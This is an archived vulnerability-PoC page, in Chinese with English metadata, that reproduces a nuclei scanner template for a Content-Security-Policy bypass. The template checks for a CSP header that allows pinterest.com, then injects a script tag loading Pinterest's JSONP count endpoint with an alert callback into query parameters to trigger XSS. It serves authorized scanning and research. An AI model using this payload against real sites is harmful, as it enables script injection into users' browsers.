---
title: 'pinterest-api-csp-bypass: Content-Security-Policy Bypass - Pinterest API'
cve: ''
severity: 中危
type: ''
vendor: ''
product: Pinterest API
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/pinterest-api-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/IAWQ_V1ZO7rD3MRVgg7TnaxtOj2U_SaYhPBYXcGc99-ToMqoVTIEOgOH9fjohFBueyZMhS_nHtD9W5zXZGjR6N7ymYzniGi91sSlSr0nMYvxEKLdFQ
references:
- https://boyet.com/blog/content-security-policy-is-hard-and-then-there-rsquo-s-pinterest-and-addthis/
- https://developers.pinterest.com/docs/api/v5/
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://github.com/renniepak/CSPBypass
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques
- https://portswigger.net/research/using-form-hijacking-to-bypass-csp
- https://www.cobalt.io/blog/csp-and-bypasses
- https://infosecwriteups.com/a-bug-hunters-guide-to-csp-bypasses-part-1-69b606fd2699
- https://github.com/PortSwigger/csp-bypass
- https://bughra.dev/posts/csp-same-origin/
---

# pinterest-api-csp-bypass: Content-Security-Policy Bypass - Pinterest API

> 数据来源：[BiuPoC](https://poc.biu.life/ti/IAWQ_V1ZO7rD3MRVgg7TnaxtOj2U_SaYhPBYXcGc99-ToMqoVTIEOgOH9fjohFBueyZMhS_nHtD9W5zXZGjR6N7ymYzniGi91sSlSr0nMYvxEKLdFQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Pinterest API
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: pinterest-api-csp-bypass

info:
  name: Content-Security-Policy Bypass - Pinterest API
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,pinterest-api,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "pinterest.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: pinterest_api_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://api.pinterest.com/v1/urls/count.json?callback=alert&url=x"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "pinterest_api_csp_xss == true"
# digest: 490a0046304402201cf99a871a6b19960995c632d825e922c9b4903f063070e56bc4f23c8c05d91c02200ad9b2e236efc97f90aa882f6b2191e548f5b99c839295d0aba1e59c87e97028:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_pinterest-api-csp-bypass-content-security-policy-bypass-pinterest-api.yaml`](../../pocs/2025/2025_pinterest-api-csp-bypass-content-security-policy-bypass-pinterest-api.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/pinterest-api-csp-bypass.yaml
- https://boyet.com/blog/content-security-policy-is-hard-and-then-there-rsquo-s-pinterest-and-addthis/
- https://developers.pinterest.com/docs/api/v5/
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://github.com/renniepak/CSPBypass
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques
- https://portswigger.net/research/using-form-hijacking-to-bypass-csp
- https://www.cobalt.io/blog/csp-and-bypasses
- https://infosecwriteups.com/a-bug-hunters-guide-to-csp-bypasses-part-1-69b606fd2699
- https://github.com/PortSwigger/csp-bypass
- https://bughra.dev/posts/csp-same-origin/
